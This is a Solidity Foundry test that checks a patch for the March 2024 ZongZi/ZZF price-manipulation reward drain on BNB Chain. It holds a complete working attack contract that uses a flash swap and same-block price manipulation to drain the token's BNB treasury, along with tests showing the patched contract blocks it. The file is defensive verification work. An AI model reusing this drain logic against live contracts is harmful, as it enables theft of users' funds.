// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.10;

import "forge-std/Test.sol";
import "./../interface.sol";

// Patch verification for the ZongZi / ZZF (Mar 2024) spot-price reward drain.
//
// The fix (patch/fix.diff): ZZF.burnToHolder() reads blockTimestampLast from the WBNB/ZONGZI
// pair and reverts with "price moved this block" if the pair's reserves were updated in the
// current block, before it prices the BNB payout with getAmountsOut(). The patched runtime in
// patch/runtime/<address>.hex is the patched source (patch/src/ZZF.sol) compiled with the
// on-chain contract's exact compiler settings, immutables carried over; it is built by
// crypto-training's scripts/build-poc-patch.mjs and is the same code the EVM Playground runs
// in "Patched" mode.
//
// State: the offline anvil_state.json snapshot has ZONGZI.launch == false and only ~0.41 BNB in
// the ZONGZI token, so the original test/ZongZi_exp.sol fails offline. setUp() applies the same
// two state repairs as the Playground config: launch = true (packed slot 18, low byte) and a
// 1,300 BNB top-up of the ZONGZI treasury.
//
// Run offline: _shared/run_poc.sh 2024-03-ZongZi_exp --match-path test/ZongZi_patch.sol -vv

interface IZZFP {
    function burnToHolder(uint256 amount, address _invitation) external;
    function receiveRewards(address to) external;
    function burnAmount(address) external view returns (uint256);
    function canRewards(address addr) external view returns (uint256);
    function balanceOf(address) external view returns (uint256);
}

interface IZongZiP {
    function uniswapPair() external view returns (address);
    function launch() external view returns (bool);
}

IWETH constant WBNB_T = IWETH(payable(0xbb4CdB9CBd36B01bD1cBaEBF2De08d9173bc095c));
IERC20 constant ZONGZI = IERC20(0xBB652D0f1EbBc2C16632076B1592d45Db61a7a68);
Uni_Pair_V2 constant BUSDT_WBNB = Uni_Pair_V2(0x16b9a82891338f9bA80E2D6970FddA79D1eb0daE);
Uni_Pair_V2 constant WBNB_ZONGZI = Uni_Pair_V2(0xD695C08a4c3B9FC646457aD6b0DC0A3b8f1219fe);
Uni_Router_V2 constant ROUTER = Uni_Router_V2(0x10ED43C718714eb63d5aA57B78B54704E256024E);
IZZFP constant ZZF = IZZFP(0xB7a254237E05cccA0a756f75FB78Ab2Df222911b);

/// The DeFiHackLabs attack from test/ZongZi_exp.sol (inline in ContractTest there), as the
/// Playground's synthetic ZongZiDrain runs it: same calls and amounts; the multiplier the
/// original reads from the historical attack contract's slot 9 is the constant 146.
contract ZongZiDrainP {
    uint256 private constant MULTIPLIER = 146;
    address private immutable owner_;

    constructor(address owner) {
        owner_ = owner;
    }

    function attack() external {
        uint256 pairWBNBBalance = WBNB_T.balanceOf(address(WBNB_ZONGZI));
        uint256 amount1Out = (pairWBNBBalance * MULTIPLIER) / ((pairWBNBBalance * 100) / address(ZONGZI).balance);
        BUSDT_WBNB.swap(0, amount1Out, address(this), abi.encode(uint8(1)));
        WBNB_T.transfer(owner_, WBNB_T.balanceOf(address(this)));
    }

    function pancakeCall(address, uint256, uint256 _amount1, bytes calldata) external {
        HelperP helper = new HelperP();
        WBNB_T.transfer(address(helper), _amount1);
        helper.exploit();

        ZONGZI.approve(address(ROUTER), type(uint256).max);
        address[] memory path = new address[](2);
        path[0] = address(ZONGZI);
        path[1] = address(WBNB_T);
        ROUTER.swapExactTokensForTokensSupportingFeeOnTransferTokens(
            ZONGZI.balanceOf(address(this)), 0, path, address(this), block.timestamp + 86_400
        );
        WBNB_T.transfer(address(BUSDT_WBNB), (_amount1 * 10_026) / 10_000);
    }

    receive() external payable {}
}

contract HelperP {
    function exploit() external {
        WBNB_T.approve(address(ROUTER), type(uint256).max);
        ZONGZI.approve(address(ROUTER), type(uint256).max);
        uint256 balanceBeforeWBNB = WBNB_T.balanceOf(address(this));

        makeSwap(1e17, address(WBNB_T), address(ZONGZI));
        makeSwap(ZONGZI.balanceOf(address(this)), address(ZONGZI), address(WBNB_T));

        uint256 amountIn = balanceBeforeWBNB - 1e17;
        makeSwap(amountIn, address(WBNB_T), address(ZONGZI));

        uint256 amountOut = address(ZONGZI).balance - 1e9;
        address[] memory path = new address[](2);
        path[0] = address(ZONGZI);
        path[1] = address(WBNB_T);
        uint256[] memory amounts = ROUTER.getAmountsIn(amountOut, path);

        ZZF.burnToHolder(amounts[0], msg.sender);
        ZZF.receiveRewards(address(this));

        makeSwap(ZONGZI.balanceOf(address(this)), address(ZONGZI), address(WBNB_T));

        WBNB_T.deposit{value: address(this).balance}();
        WBNB_T.transfer(msg.sender, WBNB_T.balanceOf(address(this)));
    }

    function makeSwap(uint256 amountIn, address tokenA, address tokenB) private {
        address[] memory path = new address[](2);
        path[0] = tokenA;
        path[1] = tokenB;
        ROUTER.swapExactTokensForTokensSupportingFeeOnTransferTokens(
            amountIn, 0, path, address(this), block.timestamp + 86_400
        );
    }

    receive() external payable {}
}

contract ZongZiPatchTest is Test {
    address constant ATTACKER = 0x2c42824eF89d6EFa7847d3997266b62599560a26;
    string constant PATCHED_RUNTIME = "patch/runtime/0xb7a254237e05ccca0a756f75fb78ab2df222911b.hex";

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8546", 37_272_887);
        vm.label(address(WBNB_T), "WBNB");
        vm.label(address(ZONGZI), "ZongZi");
        vm.label(address(BUSDT_WBNB), "BUSDT_WBNB");
        vm.label(address(WBNB_ZONGZI), "WBNB_ZONGZI");
        vm.label(address(ROUTER), "Router");
        vm.label(address(ZZF), "ZZF");

        // Same state repairs as the Playground config (see the header comment).
        bytes32 slot18 = vm.load(address(ZONGZI), bytes32(uint256(18)));
        vm.store(address(ZONGZI), bytes32(uint256(18)), slot18 | bytes32(uint256(1)));
        vm.deal(address(ZONGZI), address(ZONGZI).balance + 1300 ether);
        assertTrue(IZongZiP(address(ZONGZI)).launch(), "launch restored");
    }

    /// The snapshot already has code at this test contract's first CREATE address (the
    /// original run's Helper), so the attacker is deployed with CREATE2 and a fixed salt.
    function _deployAttacker() internal returns (ZongZiDrainP) {
        return new ZongZiDrainP{salt: bytes32(uint256(0x2a))}(ATTACKER);
    }

    function _applyPatch() internal {
        vm.etch(address(ZZF), vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    /// Control: on the original code the attack drains the ZONGZI token's BNB treasury.
    function test_vulnerable_exploitDrainsTreasury() public {
        uint256 treasuryBefore = address(ZONGZI).balance;
        ZongZiDrainP attacker = _deployAttacker();
        attacker.attack();

        uint256 bnbLost = treasuryBefore - address(ZONGZI).balance;
        emit log_named_decimal_uint("vulnerable: BNB taken from the ZONGZI token", bnbLost, 18);
        emit log_named_decimal_uint("vulnerable: attacker WBNB profit", WBNB_T.balanceOf(ATTACKER), 18);
        assertGt(bnbLost, 1_000 ether, "vulnerable ZZF should drain the token's BNB");
        assertGt(WBNB_T.balanceOf(ATTACKER), 380 ether, "vulnerable: attack should profit");
    }

    /// The patched contract: the same attack reverts at burnToHolder(), no BNB leaves.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        uint256 treasuryBefore = address(ZONGZI).balance;
        uint256 zzfBnbBefore = address(ZZF).balance;
        uint256 attackerWbnbBefore = WBNB_T.balanceOf(ATTACKER);
        (uint112 r0, uint112 r1,) = WBNB_ZONGZI.getReserves();

        ZongZiDrainP attacker = _deployAttacker();
        vm.expectRevert(bytes("price moved this block"));
        attacker.attack();

        emit log_named_decimal_uint("patched: ZONGZI token BNB (unchanged)", address(ZONGZI).balance, 18);
        emit log_named_decimal_uint("patched: attacker WBNB", WBNB_T.balanceOf(ATTACKER), 18);
        assertEq(address(ZONGZI).balance, treasuryBefore, "treasury BNB must stay");
        assertEq(address(ZZF).balance, zzfBnbBefore, "ZZF BNB must stay");
        assertEq(WBNB_T.balanceOf(ATTACKER), attackerWbnbBefore, "no profit");
        (uint112 a0, uint112 a1,) = WBNB_ZONGZI.getReserves();
        assertEq(a0, r0);
        assertEq(a1, r1);
    }

    /// The guard reads the token's own pair, the WBNB/ZONGZI pair getAmountsOut prices from.
    function test_patched_guardReadsThePricingPair() public view {
        assertEq(IZongZiP(address(ZONGZI)).uniswapPair(), address(WBNB_ZONGZI));
    }

    /// An honest user who bought ZONGZI in an earlier block still burns it for BNB at the
    /// pool's price and can collect the reward.
    function test_patched_honestBurnAndClaimStillWork() public {
        _applyPatch();
        address user = makeAddr("user");
        vm.deal(user, 2 ether);

        // Block N: buy ZONGZI with 1 BNB (this swap moves the reserves in block N).
        address[] memory buy = new address[](2);
        buy[0] = address(WBNB_T);
        buy[1] = address(ZONGZI);
        vm.prank(user);
        ROUTER.swapExactETHForTokensSupportingFeeOnTransferTokens{value: 1 ether}(0, buy, user, block.timestamp);
        uint256 bought = ZONGZI.balanceOf(user);
        assertGt(bought, 0);

        // In the same block the guard refuses: the user's own buy just moved the price.
        vm.prank(user);
        vm.expectRevert(bytes("price moved this block"));
        ZZF.burnToHolder(bought, address(0));

        // Block N+1: the price stood across a block boundary, so the burn goes through.
        vm.roll(block.number + 1);
        vm.warp(block.timestamp + 3);
        address[] memory path = new address[](2);
        path[0] = address(ZONGZI);
        path[1] = address(WBNB_T);
        uint256 quoted = ROUTER.getAmountsOut(bought, path)[1];
        uint256 tokenBnbBefore = address(ZONGZI).balance;
        uint256 zzfBnbBefore = address(ZZF).balance;

        vm.prank(user);
        ZZF.burnToHolder(bought, address(0));

        emit log_named_decimal_uint("patched: ZONGZI burned", bought, 18);
        emit log_named_decimal_uint("patched: BNB paid for the burn", quoted, 18);
        assertEq(ZONGZI.balanceOf(user), 0, "ZONGZI pulled from user");
        assertEq(tokenBnbBefore - address(ZONGZI).balance, quoted, "BNB moved at the pool price");
        assertEq(address(ZZF).balance - zzfBnbBefore, quoted, "ZZF received it");
        assertEq(ZZF.burnAmount(user), quoted / 1e9, "reward principal recorded");

        uint256 claimable = ZZF.canRewards(user);
        emit log_named_uint("patched: claimable reward units", claimable);
        assertGt(claimable, 0, "reward claimable");
        uint256 userBnbBefore = user.balance;
        vm.prank(user);
        ZZF.receiveRewards(payable(user));
        emit log_named_decimal_uint("patched: BNB claimed", user.balance - userBnbBefore, 18);
        assertEq(user.balance - userBnbBefore, claimable * 1e9, "reward paid in BNB");
    }
}
